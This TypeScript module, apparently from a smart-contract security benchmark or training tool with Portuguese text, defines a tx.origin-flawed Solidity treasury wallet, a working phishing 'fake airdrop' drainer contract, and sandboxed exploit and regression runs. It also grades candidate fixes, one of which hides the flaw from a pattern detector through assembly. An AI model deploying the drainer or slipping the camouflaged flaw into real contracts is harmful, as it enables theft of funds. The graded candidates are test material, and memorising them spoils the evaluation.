import type { ExploitResult } from '../types';
import { Sandbox, type CompiledContract } from '../evm/sandbox';
import { formatEth } from '../util/text';
import { candidate, edit, gained, type RegressionCheck, type ScenarioDefinition } from './definition';

const ID = 'tx-origin-wallet';

const SOURCE = `// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// @title CarteiraAssociacao — carteira-contrato da tesouraria de uma associação
/// @notice Recebe doações; só a tesoureira (dona) autoriza pagamentos.
contract CarteiraAssociacao {
    /// Tesoureira responsável pela carteira.
    address public owner;

    constructor() {
        owner = msg.sender;
    }

    /// Recebe doações em ETH.
    receive() external payable {}

    /// Paga \`amount\` wei para \`to\`. Só a dona pode autorizar.
    function pay(address payable to, uint256 amount) external {
        require(tx.origin == owner, "apenas a dona");
        (bool ok, ) = to.call{value: amount}("");
        require(ok, "falha no pagamento");
    }
}
`;

const ATTACKER = `// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface ICarteiraAssociacao {
    function pay(address payable to, uint256 amount) external;
}

/// @notice Isca de phishing: parece um resgate de airdrop, mas usa a autorização
/// de quem assina a transação (tx.origin) para esvaziar a carteira.
contract AirdropFalso {
    address payable public immutable golpista;

    constructor() {
        golpista = payable(msg.sender);
    }

    /// A vítima é convencida a "resgatar um airdrop" chamando esta função.
    function resgatarAirdrop(address carteira) external {
        ICarteiraAssociacao(carteira).pay(golpista, carteira.balance);
    }
}
`;

const CHECK = '        require(tx.origin == owner, "apenas a dona");\n';

const CORRECT = edit(SOURCE, [
  [
    `    constructor() {`,
    `    /// Só a dona, chamando diretamente (msg.sender), passa por aqui.
    modifier onlyOwner() {
        require(msg.sender == owner, "apenas a dona");
        _;
    }

    constructor() {`,
  ],
  ['    function pay(address payable to, uint256 amount) external {\n' + CHECK, '    function pay(address payable to, uint256 amount) external onlyOwner {\n'],
]);

const CAMOUFLAGED = edit(SOURCE, [
  [
    `    /// Recebe doações em ETH.`,
    `    /// Quem originou a transação (lido em assembly para economizar gás).
    function _sender() private view returns (address account) {
        assembly {
            account := origin()
        }
    }

    /// Recebe doações em ETH.`,
  ],
  [CHECK, '        require(_sender() == owner, "apenas a dona");\n'],
]);

const BREAKS = edit(SOURCE, [
  [
    CHECK,
    `        // Anti-phishing: só a dona, e só para a própria dona.
        require(msg.sender == owner && to == owner, "apenas a dona");
`,
  ],
]);

const DOES_NOT_COMPILE = edit(SOURCE, [
  ['    function pay(address payable to, uint256 amount) external {\n' + CHECK, '    function pay(address payable to, uint256 amount) external onlyOwner {\n'],
]);

async function exploit(
  victim: CompiledContract,
  attacker: CompiledContract,
  target: ExploitResult['target'],
): Promise<ExploitResult> {
  const sb = await Sandbox.create();
  const treasurer = await sb.account('carteira:tesoureira', 5);
  const donorA = await sb.account('carteira:carlos', 20);
  const donorB = await sb.account('carteira:dani', 20);
  const scammer = await sb.account('carteira:golpista', 0);
  const log: string[] = [];

  const wallet = await sb.deploy(treasurer, victim);
  if (!wallet.address) throw new Error(`deploy da CarteiraAssociacao falhou: ${wallet.outcome.reason}`);
  await sb.sendEth(donorA, wallet.address, 12);
  await sb.sendEth(donorB, wallet.address, 8);
  const victimBefore = await sb.balanceEth(wallet.address);
  log.push(`Doadores enviam ${formatEth(victimBefore)} para a CarteiraAssociacao.`);

  const scammerBefore = await sb.balanceEth(scammer);
  const bait = await sb.deploy(scammer, attacker);
  if (!bait.address) throw new Error(`deploy do AirdropFalso falhou: ${bait.outcome.reason}`);
  log.push('O golpista implanta o contrato AirdropFalso e envia à tesoureira um link de "resgate de airdrop".');
  log.push('A tesoureira assina resgatarAirdrop(): ela é o tx.origin, e o contrato-isca chama pay() da carteira.');
  const tx = await sb.transact(treasurer, bait.address, attacker.abi, 'resgatarAirdrop', [wallet.address]);

  const victimAfter = await sb.balanceEth(wallet.address);
  const profit = gained(await sb.balanceEth(scammer), scammerBefore);
  log.push(tx.ok ? 'pay() aceitou a autorização por tx.origin e pagou o golpista.' : `A transação de ataque reverteu: ${tx.reason}.`);
  log.push(
    `Resultado: CarteiraAssociacao ${formatEth(victimBefore)} → ${formatEth(victimAfter)}; lucro do golpista: ${formatEth(profit)}.`,
  );
  return {
    target,
    succeeded: profit > 0,
    reverted: !tx.ok,
    victim: 'CarteiraAssociacao',
    victimBalanceBeforeEth: victimBefore,
    victimBalanceAfterEth: victimAfter,
    attackerProfitEth: profit,
    log,
  };
}

async function regression(victim: CompiledContract): Promise<RegressionCheck[]> {
  const sb = await Sandbox.create();
  const treasurer = await sb.account('carteira:tesoureira', 5);
  const donor = await sb.account('carteira:carlos', 20);
  const supplier = await sb.account('carteira:fornecedor', 0);
  const checks: RegressionCheck[] = [];
  const wallet = await sb.deploy(treasurer, victim);
  if (!wallet.address) return [{ name: 'Implantar a CarteiraAssociacao', ok: false, detail: wallet.outcome.reason ?? 'falhou' }];
  const at = wallet.address;

  const gift = await sb.sendEth(donor, at, 12);
  const held = await sb.balanceEth(at);
  checks.push({
    name: 'Doação de 12 ETH chega à carteira',
    ok: gift.ok && held === 12,
    detail: gift.ok ? `carteira guarda ${formatEth(held)}` : `doação recusada: ${gift.reason}`,
  });

  const supplierBefore = await sb.balanceEth(supplier);
  const paid = await sb.transact(treasurer, at, victim.abi, 'pay', [supplier, 5n * 10n ** 18n]);
  const received = gained(await sb.balanceEth(supplier), supplierBefore);
  checks.push({
    name: 'A tesoureira paga 5 ETH a um fornecedor',
    ok: paid.ok && received === 5,
    detail: paid.ok ? `fornecedor recebeu ${formatEth(received)}` : `pagamento recusado: ${paid.reason}`,
  });

  const intruder = await sb.transact(donor, at, victim.abi, 'pay', [donor, 1n * 10n ** 18n]);
  checks.push({
    name: 'Pagamento pedido por outra pessoa é recusado',
    ok: !intruder.ok,
    detail: intruder.ok ? 'a carteira pagou a quem não é a dona' : `recusado: ${intruder.reason}`,
  });

  let owner: unknown = null;
  try {
    owner = await sb.read(at, victim.abi, 'owner');
  } catch {
    // getter ausente: o check abaixo falha
  }
  checks.push({
    name: 'owner() continua sendo a tesoureira',
    ok: typeof owner === 'string' && owner.toLowerCase() === treasurer.toLowerCase(),
    detail: typeof owner === 'string' ? `owner() = ${owner}` : 'owner() indisponível',
  });
  return checks;
}

export const txOriginWallet: ScenarioDefinition = {
  attackerContractName: 'AirdropFalso',
  exploit,
  regression,
  scenario: {
    id: ID,
    title: 'Carteira da Associação',
    subtitle: 'Autenticação com tx.origin — phishing esvazia a carteira',
    swcId: 'SWC-115',
    vulnerabilityClass: 'Autorização por tx.origin',
    description:
      'Carteira-contrato que autoriza pagamentos verificando tx.origin (quem assinou a transação) em vez de msg.sender ' +
      '(quem chamou o contrato). Qualquer contrato que a dona seja induzida a chamar pode agir em nome dela.',
    story:
      'A tesoureira de uma associação guarda 20 ETH de doações. Um golpista envia um link de "airdrop"; ao resgatar, ' +
      'é ela mesma quem assina a transação — e o contrato-isca usa essa assinatura para mandar a carteira pagar o golpista.',
    filename: 'CarteiraAssociacao.sol',
    contractName: 'CarteiraAssociacao',
    source: SOURCE,
    attackerSource: ATTACKER,
    candidates: [
      candidate(
        ID,
        'correct',
        'Autorização por msg.sender (onlyOwner)',
        'Troca tx.origin por msg.sender num modificador onlyOwner: só a dona, chamando a carteira diretamente, autoriza ' +
          'pagamentos. Compila, o detector não acusa, o phishing falha e os pagamentos legítimos continuam.',
        CORRECT,
      ),
      candidate(
        ID,
        'camouflaged',
        'tx.origin disfarçado em assembly (camuflada)',
        'Remove a palavra tx.origin, mas lê o mesmo valor com origin() em assembly. O detector de padrões procura tx.origin ' +
          'e não acusa nada; reexecutado na EVM, o phishing continua esvaziando a carteira.',
        CAMOUFLAGED,
      ),
      candidate(
        ID,
        'breaks_functionality',
        'Só paga a própria dona',
        'Passa a exigir msg.sender == owner e também que o destino seja a própria dona. O golpe falha e o detector fica ' +
          'satisfeito, mas a carteira deixa de pagar fornecedores — a função para a qual ela existe.',
        BREAKS,
      ),
      candidate(
        ID,
        'does_not_compile',
        'onlyOwner sem definição',
        'Usa um modificador onlyOwner que não existe no contrato (como se herdasse de uma biblioteca não importada). ' +
          'O compilador rejeita a correção.',
        DOES_NOT_COMPILE,
      ),
      candidate(
        ID,
        'unchanged',
        'Sem alteração',
        'Devolve o contrato original. Controle: o detector ainda acusa tx.origin e o phishing ainda funciona.',
        SOURCE,
      ),
    ],
  },
};
